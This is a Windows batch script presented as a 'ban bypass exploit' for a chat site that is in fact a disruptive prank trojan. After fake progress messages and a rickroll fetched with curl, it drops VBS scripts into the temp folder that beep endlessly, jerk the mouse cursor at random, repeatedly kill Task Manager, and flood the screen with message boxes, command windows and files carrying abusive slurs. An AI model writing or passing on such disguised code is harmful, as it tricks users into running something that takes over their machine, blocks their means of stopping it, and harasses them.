@off
setlocal enabledelayedexpansion
title BONZIWORLD.EU - BAN BYPASS EXPLOIT

:: --- YOUR CUSTOM INTRO ---
echo Saving session...
timeout /t 1 >nul
cls
echo Configuring...
timeout /t 2 >nul
cls
echo Please wait...
timeout /t 2 >nul
cls
title GET RICKROLLED!!! FOOL!!!
:: This will play the ASCII animation. User must press Ctrl+C to "escape" 
:: or you can tell them to watch it. I'll add a timeout so it proceeds automatically.
start /b curl ascii.live/can-you-hear-me
timeout /t 10 >nul
taskkill /f /im curl.exe >nul 2>&1
cls

:: --- PREPARING CHAOS SCRIPTS ---
echo set WshShell = WScript.CreateObject("WScript.Shell") > %temp%\beep.vbs
echo Do while True >> %temp%\beep.vbs
echo WScript.StdOut.Write Chr(7) >> %temp%\beep.vbs
echo WScript.Sleep 400 >> %temp%\beep.vbs
echo Loop >> %temp%\beep.vbs

echo Set pos = CreateObject("WScript.Shell") > %temp%\cursor.vbs
echo Do >> %temp%\cursor.vbs
echo pos.Run "powershell [Reflection.Assembly]::LoadWithPartialName('System.Windows.Forms'); [System.Windows.Forms.Cursor]::Position = New-Object System.Drawing.Point((Get-Random -Max 1000), (Get-Random -Max 800))", 0 >> %temp%\cursor.vbs
echo WScript.Sleep 50 >> %temp%\cursor.vbs
echo Loop >> %temp%\cursor.vbs

echo Do > %temp%\kill.vbs
echo CreateObject("WScript.Shell").Run "taskkill /f /im taskmgr.exe", 0, True >> %temp%\kill.vbs
echo WScript.Sleep 300 >> %temp%\kill.vbs
echo Loop >> %temp%\kill.vbs

:: --- THE TRIGGER ---
color 05
echo msgbox "Did you really think, that he wouldn't notice?, notice your bullshit?", 16, "SYSTEM ERROR" > %temp%\final.vbs
start /wait %temp%\final.vbs

:: --- THE 20 SECOND CHAOS START ---
cls
color 04
title CRITICAL SYSTEM FAILURE
start /b wscript %temp%\beep.vbs
start /b wscript %temp%\cursor.vbs
start /b wscript %temp%\kill.vbs

:: Spasm windows and files
for /L %%x in (1,1,15) do (
    echo YOU OLAF YOU CUMSNOW BITCH > spam_%%x.txt
    echo x=msgbox("YOU OLAF YOU CUMSNOW BITCH", 16, "YOU OLAF YOU CUMSNOW BITCH") > %temp%\spam_%%x.vbs
    start /b wscript %temp%\spam_%%x.vbs
    start /min cmd /k "color 4f & echo YOU OLAF YOU CUMSNOW BITCH"
)

:: Wait 20 Seconds
timeout /t 20 /nobreak >nul

:: --- CLEANUP ---
taskkill /f /im wscript.exe >nul 2>&1
taskkill /f /im cmd.exe /fi "windowtitle ne BONZIWORLD*" >nul 2>&1
cls

:: Final Message
echo msgbox "Don't do shit like these", 48, "Bathwater.msi" > %temp%\last.vbs
start /wait %temp%\last.vbs
echo Don't do shit like these
pause >nul
